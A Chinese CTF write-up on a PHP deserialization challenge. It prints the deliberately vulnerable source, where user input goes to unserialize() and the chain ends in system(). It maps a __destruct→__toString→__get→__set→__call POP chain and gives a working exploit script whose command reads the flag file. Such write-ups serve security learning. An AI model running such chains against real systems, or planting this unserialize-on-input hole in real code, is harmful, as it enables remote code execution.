---
title: "[SWPU 2024 新生引导] Ser3：__destruct→__toString→__get→__set→__call 五环魔术方法 POP 链打到 RCE"
date: 2026-12-14 09:40:37 +0800
categories: [CTF竞赛]
tags: [PHP反序列化, POP链, 魔术方法, __toString, __get, __set, __call, SWPU]
---

一道把 PHP 五个魔术方法串成一条完整 POP 链的入门好题，unserialize($a) 之后不用任何额外条件就能一路触发到 system()。链条从 step0ne 开始：脚本结束时 __destruct 执行 $this->mimi=='nohajimi'，把 mimi 设成 steptw0 对象，对象参与 == 比较被当字符串触发 __toString；后者执行 $this->maomao->nohajimi，maomao 设成 stepthr33，读不存在的属性触发 __get；__get 里 $this->ju->sanhua='cute'，ju 设成 stepf0ur，写不存在的属性触发 __set；__set 里 $this->nainiu->funny()，nainiu 设成 stepfinall，调不存在的方法触发 __call；最后 __call 执行 system($this->momo)，momo 填 tac /flag 即 RCE。文章用一张链路图把每一环「当前对象→下一环对象→触发哪个魔术方法→执行什么语句」全部标出来，再给出五个类的 EXP：只保留 mimi/maomao/ju/nainiu/momo 五个关键属性、逐级 new 再互相赋值、echo serialize($s1)。属性名故意写成 mimi/miao/maomao/maoer 这类卖萌词干扰视线，但触发关系其实很规整，适合当魔术方法链的第一套练习题。
```
 <?php
highlight_file(__FILE__);
error_reporting(0);
class step0ne{
    public $mimi;
    public $miao;
    public function __destruct(){
        $this->mimi=='nohajimi';
    }
}
class steptw0{
    public $maomao;

    public $maoer;
    public function __tostring(){
        $this->maomao->nohajimi;
    }
}
class stepthr33{
    public $ju;

    public $sanhua;
    public function __get($name){
        $this->ju->sanhua='cute';
    }
}
class stepf0ur{
    public $nainiu;
    public $momo;
    public function __set($name, $value){
        $this->nainiu->funny();

    }
}
class stepfinall{
    public $momo;
    public $shufu;
    public function __call($method, $args){
        system($this->momo);
    }
}
$a=$_GET['CTF'];
unserialize($a);
```
## 完整触发链路（一次看全）
```
unserialize($a)
   │ 创建 step0ne 对象
   ▼ 脚本结束 → step0ne 被销毁
__destruct()                              ← 自动触发，无需条件
   │ 执行 $this->mimi=='nohajimi'
   ▼ mimi=steptw0对象，== 比较 → 转字符串
__toString()                              ← 对象被当字符串
   │ 执行 $this->maomao->nohajimi
   ▼ maomao=stepthr33对象，属性不存在
__get('nohajimi')                         ← 读不存在的属性
   │ 执行 $this->ju->sanhua='cute'
   ▼ ju=stepf0ur对象，属性不存在，赋值
__set('sanhua','cute')                    ← 写不存在的属性
   │ 执行 $this->nainiu->funny()
   ▼ nainiu=stepfinall对象，方法不存在
__call('funny',[])                        ← 调不存在的方法
   │ 执行 system($this->momo)
   ▼
RCE！🎉
```
EXP
```
<?php
class step0ne{
    public $mimi;
}
class steptw0{
    public $maomao;
}
class stepthr33{
    public $ju;
}
class stepf0ur{
    public $nainiu;
}
class stepfinall{
    public $momo="tac /flag";
}

$s1=new step0ne();
$s2=new steptw0();
$s3=new stepthr33();
$s4=new stepf0ur();
$s5=new stepfinall();

$s1->mimi=$s2;
$s2->maomao=$s3;
$s3->ju=$s4;
$s4->nainiu=$s5;

echo serialize($s1);
```
![image-20260806200146-f7yekd3](https://toxic1-sudo.github.io/assets/posts/swpu2024-ser3-magic-pop-chain/image-20260806200146-f7yekd3.png)
